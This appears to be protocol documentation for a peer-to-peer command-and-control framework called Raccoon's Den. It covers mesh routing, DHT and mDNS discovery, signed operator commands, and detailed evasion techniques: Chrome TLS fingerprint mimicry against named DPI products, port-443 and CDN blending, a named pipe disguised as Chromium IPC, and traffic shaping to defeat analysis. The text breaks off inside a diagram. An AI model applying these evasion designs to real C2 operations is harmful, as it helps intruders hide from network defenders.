# Protocol Reference

This document describes every protocol and cryptographic primitive used in Raccoon's Den, how they interact, and why each was chosen.

---

## Protocol Stack Overview

```mermaid
graph TB
    subgraph "Application Layer"
        c2["C2 Protocol<br/>/app/sync/1.0.0"]
        file["File Transfer<br/>/app/file/1.0.0"]
        ipc["IPC Protocol<br/>JSON + newline"]
    end

    subgraph "Routing & Discovery Layer"
        gossip["GossipSub 1.1<br/>Pub/Sub Mesh Routing"]
        kad["Kademlia DHT<br/>Peer Discovery (WAN)"]
        mdns["mDNS<br/>Peer Discovery (LAN)"]
        pex["PeerExchange<br/>Passive Peer Sharing"]
        deaddrop["Dead-Drop Cascade<br/>Encrypted Rendezvous (PSK)"]
    end

    subgraph "Security Layer"
        noise_proto["Noise Protocol<br/>XX Handshake Pattern"]
        knock["Knock + Gatekeeper<br/>HMAC-SHA256 + Cover Site"]
        obfs["Wire Obfuscation<br/>AES-256-CTR keystream"]
        ed25519["Ed25519<br/>Command Signing"]
        replay["Replay Protection<br/>LRU Dedup + Expiry"]
        envelope["NaCl Secretbox Envelope<br/>XSalsa20-Poly1305"]
        shaper["Traffic Shaper<br/>Padding + Heartbeat + Burst"]
    end

    subgraph "Transport Layer"
        utls["uTLS Wrapper (optional)<br/>Chrome 133 JA3/JA4 Mimicry"]
        tcp["TCP<br/>Default Transport"]
        ws["WebSocket<br/>Port 443 Blending"]
        relay["Circuit Relay v2<br/>NAT Traversal"]
        poll["HTTPS Polling<br/>Beacon Fallback"]
        cdn["CDN Fronting<br/>Edge Blending"]
    end

    subgraph "DNS Layer"
        doh["DNS-over-HTTPS (optional)<br/>RFC 8484"]
    end

    subgraph "Local IPC Transport"
        unix["Unix Domain Socket<br/>/tmp/.dbus-session-bus"]
        pipe["Windows Named Pipe<br/>#92;#92;.#92;pipe#92;mojo.8524.*"]
    end

    c2 --> gossip
    c2 --> noise_proto
    file --> noise_proto
    gossip --> noise_proto
    gossip --> pex
    kad --> noise_proto
    noise_proto --> utls
    utls --> knock
    knock --> obfs
    obfs --> tcp
    noise_proto --> ws
    noise_proto --> relay
    doh -.->|resolves| tcp
    doh -.->|resolves| ws
    deaddrop -.->|"resolves peers"| kad
    deaddrop -.->|"NaCl Secretbox (PSK)"| doh
    c2 -.->|"P2P blocked"| poll
    cdn -.->|fronts| poll
    ipc --> unix
    ipc --> pipe
    ed25519 -.->|signs| c2
    replay -.->|dedup| c2
    envelope -.->|wraps| c2
    shaper -.->|normalizes| c2

    style c2 fill:#2d6a4f,color:#fff
    style noise_proto fill:#1b4332,color:#fff
    style ed25519 fill:#8B0000,color:#fff
    style gossip fill:#1b4332,color:#fff
    style kad fill:#4a1942,color:#fff
    style knock fill:#6b3a2a,color:#fff
    style obfs fill:#6b3a2a,color:#fff
    style deaddrop fill:#4a1942,color:#fff
    style poll fill:#4a1942,color:#fff
```

---

## 1. Noise Protocol (Transport Encryption)

The [Noise Protocol Framework](http://www.noiseprotocol.org/) provides authenticated, encrypted transport for every peer-to-peer connection. Raccoon's Den uses the **Noise XX handshake pattern** via libp2p's built-in implementation.

### Why Noise?

| Property | Detail |
|---|---|
| **Forward secrecy** | Ephemeral Diffie-Hellman keys per session. Compromising a long-term key does not decrypt past traffic. |
| **Mutual authentication** | Both peers prove identity during the handshake. No unauthenticated connections. |
| **No static certificates** | Unlike TLS, there are no X.509 certificates, no CAs, no JA3 fingerprints. With `--tls-mimic`, the Noise handshake runs inside a uTLS tunnel whose JA3/JA4 matches Chrome. |
| **Zero configuration** | libp2p negotiates Noise automatically. No cert provisioning or rotation. |

### XX Handshake Pattern

The XX pattern is a 3-message handshake where both sides transmit their static keys encrypted under ephemeral keys:

```mermaid
sequenceDiagram
    participant I as Initiator (Rascal A)
    participant R as Responder (Rascal B)

    Note over I: Generate ephemeral key e_I

    I->>R: 1. e_I (initiator's ephemeral public key)
    Note over R: Generate ephemeral key e_R<br/>DH(e_R, e_I) → shared secret

    R->>I: 2. e_R, ENCRYPT(s_R, payload_R)
    Note over I: DH(e_I, e_R) → shared secret<br/>DH(e_I, s_R) → authentication<br/>Decrypt responder's static key

    I->>R: 3. ENCRYPT(s_I, payload_I)
    Note over R: DH(e_R, s_I) → authentication<br/>Decrypt initiator's static key

    Note over I,R: Session keys derived from DH chain<br/>All subsequent traffic encrypted
```

### Key Derivation

```
e_I, e_R = ephemeral Curve25519 keys (per session)
s_I, s_R = static Ed25519 keys (per process lifetime)

Chaining Key (CK) evolution:
  CK_0 = HASH("Noise_XX_25519_ChaChaPoly_SHA256")
  CK_1 = HKDF(CK_0, DH(e_I, e_R))
  CK_2 = HKDF(CK_1, DH(e_I, s_R))
  CK_3 = HKDF(CK_2, DH(s_I, e_R))

Transport keys = HKDF(CK_3)
```

Each rascal generates a **fresh Ed25519 keypair at startup** — the static key `s` is ephemeral to the process lifetime. After a reboot, the node has a new identity with no cryptographic link to the previous one.

### Network Perspective

```mermaid
graph LR
    subgraph "What an observer sees"
        obs["Network Tap / IDS"]
        note["Encrypted bytes on TCP/WS<br/>No static fingerprint<br/>No certificate to extract<br/>No JA3 hash to match"]
    end

    subgraph "What's actually happening"
        a[Rascal A] -->|"Noise XX + ChaChaPoly"| b[Rascal B]
        b -->|"Noise XX + ChaChaPoly"| a
    end

    obs -.->|"sees only"| note

    style obs fill:#6b3a2a,color:#fff
    style note fill:#4a1942,color:#fff
```

---

## 2. GossipSub 1.1 (Mesh Routing)

[GossipSub](https://github.com/libp2p/specs/blob/master/pubsub/gossipsub/gossipsub-v1.1.md) is the pub/sub routing protocol that forms the backbone of message delivery. Every C2 message that can't be delivered via direct stream is published to a shared GossipSub topic.

### Mesh Parameters

| Parameter | Value | Purpose |
|---|---|---|
| **D** (target degree) | 6 | Each node maintains mesh connections to 6 peers |
| **D_lo** (min degree) | 4 | Below this, the node actively GRAFTs new peers |
| **D_hi** (max degree) | 8 | Above this, the node PRUNEs excess peers |
| **PeerExchange** | enabled | Nodes share peer information during PRUNE |
| **FloodPublish** | disabled | Messages follow the mesh graph, not broadcast |

### Topic Structure

```
Topic: update/feed/1.0.0
  ├── MsgTypeCommand   (operator → target, signed)
  ├── MsgTypeResponse  (target → operator, unsigned)
  ├── MsgTypePing      (radar broadcast, source → *)
  ├── MsgTypePong      (radar reply, target → source)
  ├── MsgTypeTopoReq   (topology request, source → *)
  └── MsgTypeTopoRes   (topology reply, target → source)
```

### Message Propagation

```mermaid
graph TD
    subgraph "GossipSub Mesh (D=6)"
        A((A)) --- B((B))
        A --- C((C))
        B --- C
        B --- D((D))
        C --- E((E))
        D --- E
        D --- F((F))
        E --- F
        E --- G((G))
        F --- G
    end

    subgraph "Message Flow: A → G"
        direction LR
        step1["A publishes to topic"] --> step2["B and C receive"]
        step2 --> step3["B → D, C → E"]
        step3 --> step4["D → F, E → F, E → G"]
        step4 --> step5["F → G (already received)"]
    end

    style A fill:#2d6a4f,color:#fff
    style G fill:#8B0000,color:#fff
```

### Self-Healing via GRAFT / PRUNE

```mermaid
sequenceDiagram
    participant A as Node A (degree=3)
    participant B as Node B
    participant C as Node C (new peer)

    Note over A: degree &lt; D_lo (4)<br/>Need more mesh peers

    A->>C: GRAFT (add me to your mesh)
    C-->>A: Accept (degree &lt; D_hi)

    Note over A: degree = 4 ✓

    Note over B: degree &gt; D_hi (8)<br/>Too many mesh peers

    B->>A: PRUNE (remove me, here are other peers via PeerExchange)
    Note over A: Receives PX peers from PRUNE<br/>Can GRAFT them later if needed
```

### Anonymity Property

The critical anonymity property of GossipSub for C2: **no node in the mesh can determine the origin of a message**. Each node only sees messages arriving from its mesh peers — a forwarded message looks identical to a locally-published one.

```mermaid
graph LR
    subgraph "Operator publishes from Node A"
        OP([Operator]) --> A((A))
    end

    A -->|"msg"| B((B))
    A -->|"msg"| C((C))
    B -->|"msg"| D((D))
    C -->|"msg"| D
    B -->|"msg"| E((E))

    subgraph "Node E perspective"
        note["Received from: B<br/>Origin: unknown<br/>Could be from A, B, or any<br/>upstream node"]
    end

    E -.-> note

    style OP fill:#2d6a4f,color:#fff
    style note fill:#4a1942,color:#fff
```

---

## 3. Kademlia DHT (WAN Peer Discovery)

[Kademlia](https://en.wikipedia.org/wiki/Kademlia) is a distributed hash table used for infrastructure-less peer discovery across the internet. Rascals use operator-provided bootstrap peers as entry points to the DHT, then advertise and discover each other under a shared rendezvous key.

### Why Kademlia?

| Property | Detail |
|---|---|
| **No hardcoded infrastructure** | Operator provides bootstrap peers via `--dht-bootstrap`. No IPFS dependency, no public endpoints. |
| **PSK-bound discovery** | When a `--psk` is set, both the rendezvous key and the DHT protocol extension are *derived* from it (see below), so different deployments cannot be correlated by a shared static string. |
| **Custom protocol isolation** | A non-standard protocol extension (`/sync` by default, PSK-derived otherwise) avoids standard DHT crawlers. |
| **Cover traffic** | Randomized jitter (advertise 25-45s, discover 20-40s between rounds; 300-1500ms bootstrap / 500-2000ms peer connect, all `crypto/rand`) masks timing patterns. |
| **Private network** | Optional PSK (`--psk`) isolates the swarm at the transport level. |

### Bootstrap and Discovery Flow

```mermaid
sequenceDiagram
    participant R as Rascal
    participant Boot as Operator Bootstrap<br/>Peers
    participant DHT as Kademlia DHT<br/>(distributed)
    participant P as Remote Rascal

    Note over R: --discovery dht --dht-bootstrap ...

    R->>Boot: Connect to bootstrap peers<br/>(with 300-1500ms jitter each)

    Note over R: DHT bootstrapped

    loop Advertise (every 25-45s, randomized)
        R->>DHT: Advertise(sync/&lt;peer-id&gt;)
        Note over DHT: Store provider record:<br/>rendezvous key → Rascal's addresses
    end

    loop Discover (every 20-40s, randomized)
        R->>DHT: FindPeers(sync/&lt;peer-id&gt;)
        DHT-->>R: PeerAddrInfo[] (addresses of matching peers)

        loop For each discovered peer
            Note over R: Skip if already connected<br/>Add to peerstore with PermanentAddrTTL
            Note over R: Jitter: 500-2000ms (crypto/rand)
            R->>P: Connect via TCP or WebSocket
            P-->>R: Noise handshake
            Note over R,P: PeerManager.Add(peer)<br/>GossipSub mesh join
        end
    end
```

### Kademlia XOR Distance

Kademlia uses XOR distance to organize peers in the DHT. Each node maintains a routing table of peers, with exponentially fewer entries for distant portions of the key space:

```mermaid
graph LR
    subgraph "Kademlia Routing Table (Node A)"
        b0["Bucket 0<br/>XOR dist: 0-1<br/>(closest peers)"]
        b1["Bucket 1<br/>XOR dist: 2-3"]
        b2["Bucket 2<br/>XOR dist: 4-7"]
        bn["Bucket N<br/>XOR dist: 2^N - 2^(N+1)<br/>(farthest peers)"]
    end

    subgraph "Rendezvous Key"
        rk["sync/&lt;peer-id&gt;<br/>↓<br/>SHA256 → 256-bit key"]
    end

    subgraph "Lookup"
        rk --> b2
        b2 -->|"iterative queries"| closest["K closest nodes<br/>to rendezvous key"]
        closest -->|"provider records"| found["Discovered Rascal<br/>addresses"]
    end

    style rk fill:#2d6a4f,color:#fff
    style found fill:#1b4332,color:#fff
```

### Rendezvous Key Structure

The rendezvous key and the DHT protocol extension are resolved from three sources,
in strict precedence order (see `pkg/discovery/dht.go`):

```
1. Explicit --rendezvous <key>   → rendezvous = "sync/" + <key>   (overrides PSK)
2. --psk set (no --rendezvous)   → rendezvous = "sync/" + IDHex(psk, "rendezvous", 16)
                                   → e.g. sync/1a2b3c4d5e6f7a8b            (IOC-R1)
3. Neither                        → rendezvous = "sync/updates"   (generic default)

Protocol extension (dht.ProtocolExtension):
  --psk set → "/" + IDHex(psk, "dhtproto", 12)  → e.g. /9f8e7d6c5b4a   (IOC-R2)
             (ALWAYS PSK-derived when a PSK is present — even if --rendezvous
              overrides the rendezvous string)
  no PSK    → "/sync"  (default)
```

`IDHex(psk, label, n)` is the shared key schedule (§14): `hex(HKDF(argon2id(psk), label))`
truncated to `n` hex characters. Both operator and rascals must share the same PSK
(or the same explicit `--rendezvous`) to find each other. Deriving the strings from the
PSK removes the former static `sync/raccoons-den` + `/sync` fingerprints (IOC-R1/R2)
that allowed cross-deployment correlation and DHT-crawler attribution.

---

## 4. mDNS (LAN Peer Discovery)

[Multicast DNS](https://en.wikipedia.org/wiki/Multicast_DNS) provides zero-configuration peer discovery on the local network segment. Rascals advertise their presence via mDNS service records and automatically connect when they discover each other.

### How It Works

```mermaid
sequenceDiagram
    participant R1 as Rascal A<br/>(newly started)
    participant LAN as Local Network<br/>(multicast 224.0.0.251:5353)
    participant R2 as Rascal B<br/>(already running)

    Note over R1: Start mDNS service<br/>Tag: _services._dns-sd

    R1->>LAN: mDNS Query: _services._dns-sd._udp.local?
    R2-->>LAN: mDNS Response:<br/>Peer ID + Multiaddrs

    Note over R1: HandlePeerFound(R2)<br/>Skip if same ID or already connected

    Note over R1: Jitter: 500-2000ms (crypto/rand)

    R1->>R2: libp2p Connect<br/>(TCP + Noise handshake)
    Note over R1,R2: PeerManager.Add(peer)<br/>GossipSub mesh join

    Note over R2: Similarly discovers R1<br/>via mDNS announcements
```

### mDNS vs DHT Comparison

```mermaid
graph LR
    subgraph "mDNS — LAN Discovery"
        mdns_scope["Scope: Local L2 segment"]
        mdns_proto["Protocol: UDP multicast<br/>224.0.0.251:5353"]
        mdns_speed["Speed: &lt; 1 second"]
        mdns_infra["Infrastructure: None<br/>Zero configuration"]
        mdns_limit["Limitation: Same subnet only"]
    end

    subgraph "DHT — WAN Discovery"
        dht_scope["Scope: Global internet"]
        dht_proto["Protocol: Kademlia via<br/>operator bootstrap peers"]
        dht_speed["Speed: 10-30 seconds<br/>(bootstrap + discovery)"]
        dht_infra["Infrastructure: Operator-provided<br/>bootstrap peers"]
        dht_limit["Limitation: Requires egress<br/>to bootstrap peer IPs"]
    end

    subgraph "Operational Modes"
        lan["--discovery mdns<br/>(default, LAN only)"]
        wan["--discovery dht<br/>(WAN via bootstrap)"]
        both["--discovery both<br/>(full coverage)"]
    end

    lan --> mdns_scope
    wan --> dht_scope
    both --> mdns_scope
    both --> dht_scope

    style lan fill:#2d6a4f,color:#fff
    style wan fill:#4a1942,color:#fff
    style both fill:#1b4332,color:#fff
```

---

## 5. Ed25519 (Command Signing)

[Ed25519](https://ed25519.cr.yp.to/) is an elliptic curve digital signature algorithm used to authenticate operator commands. Every command sent through the mesh is signed with the operator's private key and verified against the public key baked into each rascal binary at compile time.

### Key Lifecycle

```mermaid
graph TD
    subgraph "Key Generation (kitgen keygen)"
        gen["crypto/ed25519.GenerateKey()"]
        gen --> priv["Private Key<br/>64 bytes, base64-encoded<br/>Kept secret by operator"]
        gen --> pub["Public Key<br/>32 bytes, base64-encoded<br/>Baked into rascal binaries"]
    end

    subgraph "Build Time (kitgen generate)"
        pub --> ldflags["-ldflags<br/>-X signing.publicKeyB64=..."]
        ldflags --> binary["Rascal Binary<br/>(public key embedded)"]
    end

    subgraph "Runtime — Signing (Controller)"
        priv --> sign["sign command:<br/>sign(SignableContent, privKey)"]
        sign --> sig["Base64 signature"]
        sig --> msg["Signed Message<br/>{..., signature: '...'}"]
    end

    subgraph "Runtime — Verification (Target Rascal)"
        msg --> verify["ed25519.Verify(<br/>  publicKey,<br/>  SignableContent,<br/>  signature<br/>)"]
        verify -->|Valid| exec["Execute command"]
        verify -->|Invalid| reject["Reject + warn log"]
    end

    style priv fill:#8B0000,color:#fff
    style pub fill:#2d6a4f,color:#fff
    style reject fill:#4a1942,color:#fff
```

### Signable Content Construction

The signature covers a deterministic subset of the message fields, deliberately excluding routing metadata:

```mermaid
graph LR
    subgraph "Message Fields"
        type["Type<br/>'command'"]
        source["Source<br/>'12D3KooW...'"]
        target["Target<br/>'12D3KooW...'"]
        payload["Payload<br/>'whoami'"]
        timestamp["Timestamp<br/>1723456789"]
        visited["Visited<br/>[node1, node2, ...]"]
        signature["Signature<br/>'base64...'"]
    end

    subgraph "SignableContent()"
        content["type|source|target|payload|timestamp"]
    end

    type --> content
    source --> content
    target --> content
    payload --> content
    timestamp --> content

    visited -.->|"EXCLUDED<br/>(changes per hop)"| content
    signature -.->|"EXCLUDED<br/>(self-referential)"| content

    style content fill:#2d6a4f,color:#fff
    style visited fill:#6b3a2a,color:#fff
    style signature fill:#6b3a2a,color:#fff
```

By excluding `Visited` and `Signature`, the signature remains valid as the message traverses multiple hops. No intermediate node can modify the payload without invalidating the signature, but routing metadata can evolve naturally.

---

## 6. WebSocket Transport (Port 443 Blending)

The WebSocket transport wraps libp2p streams in WebSocket connections on port 443, making C2 traffic indistinguishable from standard HTTPS/WebSocket traffic to network observers.

### Traffic Comparison

```mermaid
graph TD
    subgraph "Normal HTTPS Traffic"
        browser["Browser"] -->|"TLS 1.3<br/>port 443"| server["Web Server"]
        note1["SYN → SYN-ACK → ACK<br/>ClientHello → ServerHello<br/>Encrypted application data"]
    end

    subgraph "Raccoon's Den WebSocket Traffic"
        rascal_a["Rascal A"] -->|"WebSocket<br/>port 443"| rascal_b["Rascal B"]
        note2["SYN → SYN-ACK → ACK<br/>HTTP Upgrade → 101 Switching<br/>Noise-encrypted frames"]
    end

    subgraph "IDS / Firewall Perspective"
        ids["Network Monitor"]
        verdict["Both look like:<br/>✓ Port 443<br/>✓ TLS-like handshake<br/>✓ Encrypted payload<br/>✓ Standard TCP behavior"]
    end

    note1 -.-> ids
    note2 -.-> ids
    ids --> verdict

    style ids fill:#6b3a2a,color:#fff
    style verdict fill:#4a1942,color:#fff
```

### WebSocket Connection Flow

```mermaid
sequenceDiagram
    participant A as Rascal A
    participant FW as Firewall / Proxy
    participant B as Rascal B<br/>(WS listener on :443)

    A->>FW: TCP SYN to port 443
    FW-->>A: SYN-ACK (port 443 allowed)
    A->>FW: ACK

    A->>B: HTTP GET / Upgrade: websocket
    B-->>A: HTTP 101 Switching Protocols

    Note over A,B: WebSocket connection established

    A->>B: WS Frame: Noise XX message 1 (e_I)
    B-->>A: WS Frame: Noise XX message 2 (e_R, s_R)
    A->>B: WS Frame: Noise XX message 3 (s_I)

    Note over A,B: Noise session established<br/>All further WS frames are Noise-encrypted

    A->>B: WS Frame: [Noise encrypted C2 data]
    B-->>A: WS Frame: [Noise encrypted response]

    Note over FW: Sees: WebSocket on 443<br/>= Normal web traffic ✓

    style FW fill:#6b3a2a,color:#fff
```

### Transport Mode Selection

```
--transport tcp      TCP only (default). Random port. Best for LAN.
--transport ws       WebSocket only. Port 443. Best for WAN stealth.
--transport both     TCP + WebSocket. Maximum connectivity.
--transport ovl      Yggdrasil overlay only. Needs -psk. No -tls-mimic. meshalt build.
--transport ovl+tcp  Overlay + TCP bridge posture. Joins overlay and TCP nodes into one mesh.
--transport rly      Public TURN relay only (§9). Needs -psk. No -tls-mimic. relayalt build.
--transport rly+tcp  Relay + TCP bridge posture. Joins relay and TCP nodes into one mesh.

Listen addresses:
  TCP:  /ip4/0.0.0.0/tcp/0          (OS-assigned random port)
  WS:   /ip4/0.0.0.0/tcp/443/ws     (or custom via --ws-port)
  OVL:  set via -ovl-listen (e.g. tls://0.0.0.0:443 or quic://0.0.0.0:0)
  RLY:  not set by the operator — the listen address IS the relayed address the
        relay allocates, /ip4/<relayed>/udp/<port>/<psk-derived-name>
```

An unknown `-transport` value is a startup error (not a silent fallback to TCP).
A `rly` mode in a build without `-tags relayalt` is also a startup error, not a
degradation to TCP.

---

## 7. uTLS Transport (TLS Fingerprint Mimicry)

When `--tls-mimic` is set, the default TCP transport is replaced by a custom transport that wraps every connection in a TLS layer whose ClientHello matches Chrome 133 (`HelloChrome_133` from [refraction-networking/utls](https://github.com/refraction-networking/utls)). The version is **pinned** rather than `HelloChrome_Auto` so the ClientHello and the HTTP `User-Agent` (§7.2) stay coupled to a single Chrome major version — a floating `Auto` would drift the JA3/JA4 away from the advertised UA and create a mismatch IOC.

### Wire Architecture

```
TCP → uTLS (Chrome JA3/JA4) → [knock §19] → [obfs §20] → Noise XX + yamux → Application data
```

The `[knock]` and `[obfs]` stages are applied by `TLSWrapper` only when their PSK-derived keys are set (via `SetKnockKey` / `obfsKey`); without a PSK the stack collapses to `TCP → uTLS → Noise`. The Noise handshake and all multiplexed streams run **inside** the TLS tunnel. A network observer (FortiGate, Zeek, Suricata) sees only a standard Chrome TLS handshake followed by encrypted application data — indistinguishable from regular HTTPS browsing.

### Connection Flow

```mermaid
sequenceDiagram
    participant A as Rascal A (dialer)
    participant DPI as DPI / Firewall
    participant B as Rascal B (listener)

    A->>B: TCP SYN
    B-->>A: SYN-ACK

    Note over A: uTLS ClientHello<br/>JA3/JA4 = Chrome 133
    A->>DPI: TLS ClientHello (Chrome fingerprint)
    DPI-->>DPI: JA3 check: matches Chrome ✓
    DPI->>B: Forward (allowed)

    B-->>A: TLS ServerHello + Certificate
    Note over A,B: TLS handshake complete

    Note over A,B: Inside TLS tunnel:
    A->>B: Noise XX message 1 (e_I)
    B-->>A: Noise XX message 2 (e_R, s_R)
    A->>B: Noise XX message 3 (s_I)

    Note over A,B: Noise session + yamux established<br/>All traffic double-encrypted

    Note over DPI: Sees: TLS 1.3 with Chrome fingerprint<br/>Cannot inspect inner Noise layer
```

### Dial vs Listen

| Direction | TLS Implementation | Fingerprint |
|---|---|---|
| **Outbound (dial)** | uTLS `HelloChrome_133` | Chrome 133 JA3/JA4 — indistinguishable from real Chrome |
| **Inbound (listen)** | Standard `crypto/tls` with self-signed ECDSA P-256 cert | Generic TLS server (no browser mimicry needed on accept side) |

### Integration with libp2p

The `UTLSTransport` replaces the default TCP transport via `libp2p.NoTransports` + `libp2p.Transport()`. It implements the full `transport.Transport` interface:

1. **Dial**: TCP connect → uTLS handshake → pass to upgrader (Noise + yamux)
2. **Listen**: TCP accept → TLS handshake → pass to upgrader
3. **CanDial**: Matches any multiaddr containing the TCP protocol component

WebSocket transport (`--transport ws`) continues to work alongside uTLS — they handle different multiaddr protocols.

### 7.1 Session-Ticket Resumption

Both the libp2p uTLS transport (`TLSWrapper`) and the standalone HTTP RoundTripper (§7.2) attach a shared `utls.NewLRUClientSessionCache(32)` to their `utls.Config`. TLS 1.3 session tickets issued by a peer are cached (up to 32) and offered on the next dial, producing an abbreviated resumption handshake — exactly as a real browser reuses tickets across page loads. Without this, every connection performed a full handshake, which is itself a fingerprint (real Chrome almost always resumes). This closes **IOC-R7**.

### 7.2 Reusable uTLS HTTP RoundTripper

Several stealth transports need an `http.RoundTripper` that speaks Chrome-fingerprinted TLS, not just the libp2p transport. `transport.NewUTLSRoundTripper(sni)` provides one and is shared by **HTTPS polling (§16)**, the **HTTP/DoH dead-drop providers (§15)**, and **CDN fronting (§17)**.

```
NewUTLSRoundTripper(sni) → dial TCP → utls.UClient(HelloChrome_133, LRU cache)
                         → ALPN negotiate ["h2","http/1.1"]
                              ├── "h2"        → golang.org/x/net/http2 client conn
                              └── "http/1.1"  → req.Write / http.ReadResponse over the conn
```

| Property | Value |
|---|---|
| **ClientHello** | `HelloChrome_133` (pinned; `ChromeMajorVersion = 133`) |
| **Default User-Agent** | `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36` — set only if the request has none; avoids the `Go-http-client/1.1` tell (**IOC-R11**) |
| **ALPN** | offers `h2, http/1.1`; picks HTTP/2 or HTTP/1.1 by the negotiated protocol |
| **Session cache** | `NewLRUClientSessionCache(32)` (§7.1) |
| **H2 knobs** | `MaxHeaderListSize = 262144`, `ReadIdleTimeout = 30s`, `PingTimeout = 15s` |
| **Proxy** | `SetProxy(url)` issues an HTTP `CONNECT` tunnel and keeps the uTLS handshake **end-to-end inside** the tunnel (closes IOC-R9 on the proxied path) |

**Documented rest-gap (IOC-R8):** full HTTP/2 SETTINGS-frame fidelity — the exact frame *order* and values Chrome sends — is **not reachable** through `x/net/http2`; only a Chrome-approximate `MaxHeaderListSize` knob is set. A DPI engine that fingerprints the H2 SETTINGS frame (not just JA3/JA4) can still distinguish this client. Reported as a residual gap, never as "eliminated."

---

## 8. IPC Protocol (Controller ↔ Rascal)

The Controller CLI never touches the P2P network. It communicates with the local rascal over a platform-specific IPC channel using a JSON-over-newline protocol.

### Transport

```mermaid
graph LR
    subgraph "Unix / macOS"
        unix_ctrl["Controller"] -->|"Unix Domain Socket"| unix_sock["/tmp/.dbus-session-bus"]
        unix_sock --> unix_rascal["Rascal"]
    end

    subgraph "Windows"
        win_ctrl["Controller"] -->|"Named Pipe"| win_pipe["#92;#92;.#92;pipe#92;mojo.8524.3120.*"]
        win_pipe --> win_rascal["Rascal"]
        note_win["Pipe name mimics Chromium Mojo IPC<br/>to blend with legitimate Chrome traffic"]
    end

    style unix_sock fill:#2d6a4f,color:#fff
    style win_pipe fill:#4a1942,color:#fff
```

### Message Types

```mermaid
sequenceDiagram
    participant C as Controller
    participant R as Rascal

    Note over C,R: 1. Synchronous Request/Response

    C->>R: {"cmd":"peers","args":[]}
    R-->>C: {"response":"[12D3KooW...]"}

    Note over C,R: 2. Async Command + Correlated Response

    C->>R: {"cmd":"send","args":["12D3KooW...","whoami"]}
    R-->>C: {"response":"cmd-id-12345"}
    Note over R: Rascal sends command via P2P mesh<br/>Waits for response from target

    R-->>C: {"response":"root","cmd_id":"cmd-id-12345","async":true}
    Note over C: WaitAsync(cmdID, timeout)<br/>Matches response by CmdID

    Note over C,R: 3. Event Notification

    R-->>C: {"event":"peer_connected","data":"12D3KooW...","async":true}
    R-->>C: {"event":"peer_disconnected","data":"12D3KooW...","async":true}
```

### Wire Format

```
Direction: bidirectional
Encoding:  JSON + newline delimiter (\n)
Framing:   Each message is a single JSON object followed by \n

Request:   {"cmd": "<command>", "args": ["<arg1>", "<arg2>"]}
Response:  {"response": "<text>"}
Async:     {"response": "<text>", "cmd_id": "<id>", "async": true}
Event:     {"event": "<type>", "data": "<payload>", "async": true}
Stream:    {"response": "<base64-frame>", "cmd_id": "<session-id>", "async": true}
```

---

## 9. C2 Message Protocol (/app/sync/1.0.0)

The C2 protocol defines the message format and routing logic for all communication between rascals in the mesh.

### Wire Format (Binary)

All messages are serialized in a compact binary wire format — no JSON field names or protobuf descriptors appear on the wire:

```
+--------+------+-------+------------------+-----+
| ver(1) | type | flags | timestamp(8 BE)  | ttl |
+--------+------+-------+------------------+-----+
| source(len16+data)  | target(len16+data)       |
| id(len16+data)      | [cmdid(len16+data)]      |
| payload(len32+data) | [signature(len16+data)]   |
| visited_count(1)    | visited[](len16+data)...  |
+-----------------------------------------------------+
```

- **Version**: `1` (1 byte)
- **Type**: `0`=command, `1`=response, `2`=ping, `3`=pong, `4`=toporeq, `5`=topores (1 byte)
- **Flags**: bit 0 = has signature, bit 1 = has cmdid (1 byte)
- **Timestamp**: Unix epoch, 8 bytes big-endian
- **TTL**: hop counter (1 byte, default 10)
- **Fields**: length-prefixed — `uint16` for short fields (source, target, id, cmdid, signature, visited entries), `uint32` for payload

### NaCl Secretbox Envelope

When a PSK is configured (`--psk`), every message is wrapped in an additional encryption layer before transmission:

```
+--------+-------------+---------------------------+
| ver(1) | nonce(24)   | ciphertext (Secretbox)    |
+--------+-------------+---------------------------+
```

- Key derivation: `Key32(psk, "envelope")` — the shared argon2id→HKDF key schedule (§14), 32-byte key
- Cipher: XSalsa20-Poly1305 (NaCl Secretbox)
- Random 24-byte nonce per message ensures ciphertext is unique even for identical plaintext

Applied on both GossipSub publishes and direct stream sends. The envelope is opened before unmarshal and sealed after marshal.

### Stream Framing

Direct libp2p streams use length-prefix framing (4-byte big-endian length + data, max 2 MB) instead of newline-delimited messages — the binary wire format may contain any byte value.

### Two-Tier Routing

```mermaid
graph TD
    send["Send(target, payload)"] --> sign{Is Command?}

    sign -->|Yes| dosign["Sign with Ed25519 private key"]
    sign -->|No| route

    dosign --> route{Target in<br/>PeerManager?}

    route -->|Yes| direct["Direct libp2p Stream<br/>/app/sync/1.0.0"]
    direct --> stream_ok{Stream<br/>opened?}
    stream_ok -->|Yes| done["Delivered O(1) ✓"]
    stream_ok -->|No| gossip

    route -->|No| gossip["GossipSub Publish<br/>Topic: update/feed/1.0.0"]
    gossip --> mesh["Mesh routing (D=6)"]
    mesh --> all["All subscribers receive"]
    all --> check{msg.Target<br/>== self?}
    check -->|Yes, Command| verify["Verify Ed25519 signature"]
    check -->|Yes, Other| process["Process message"]
    check -->|No| drop["Silent drop"]

    verify -->|Valid| process
    verify -->|Invalid| reject["Reject + warn"]

    style done fill:#2d6a4f,color:#fff
    style drop fill:#4a1942,color:#fff
    style reject fill:#8B0000,color:#fff
```

### Loop Prevention

Each message carries a `Visited` list and a `TTL` counter (default 10). Before processing:

1. **Visited check**: If this node's ID is already in `Visited`, the message is silently dropped
2. **TTL check**: If `TTL <= 0`, the message is dropped
3. On forwarding: the node adds its ID to `Visited` and decrements `TTL`

For GossipSub-routed messages, loop prevention is handled by GossipSub's built-in message deduplication (message ID cache). The `Visited`/`TTL` mechanism primarily protects the direct stream path.

### Traffic Normalization (Shaper)

When a PSK is configured, the protocol enables a traffic shaper with three anti-analysis mechanisms:

| Mechanism | Detail |
|---|---|
| **Constant-rate padding** | Every outgoing message is padded to the next 128-byte block boundary (max 2048 bytes). The first 4 bytes encode the real data length; the remainder is `crypto/rand` fill. Receivers strip padding via the length prefix. This defeats packet-length analysis. |
| **Jittered heartbeats** | A background goroutine emits cover traffic at randomized intervals (15-45s, `crypto/rand`). Cover frames start with `0xFF` + 4 zero bytes and are silently discarded by receivers. An observer sees continuous traffic regardless of whether real commands are active. |
| **Burst shaping** | Real messages pass through a queue with randomized send intervals (25-100ms jitter). Instead of emitting bursts of messages when a command is issued, the shaper normalizes the output cadence, breaking temporal correlation between operator actions and network events. |

```mermaid
graph LR
    send["publishMessage()"] --> pad["PadMessage()<br/>128-byte blocks"]
    pad --> queue["Shaper Queue<br/>(cap 256)"]
    queue --> drain["drainLoop<br/>jittered interval"]
    drain --> seal["Envelope.Seal()<br/>(NaCl Secretbox)"]
    seal --> pub["rawPublish()<br/>GossipSub"]

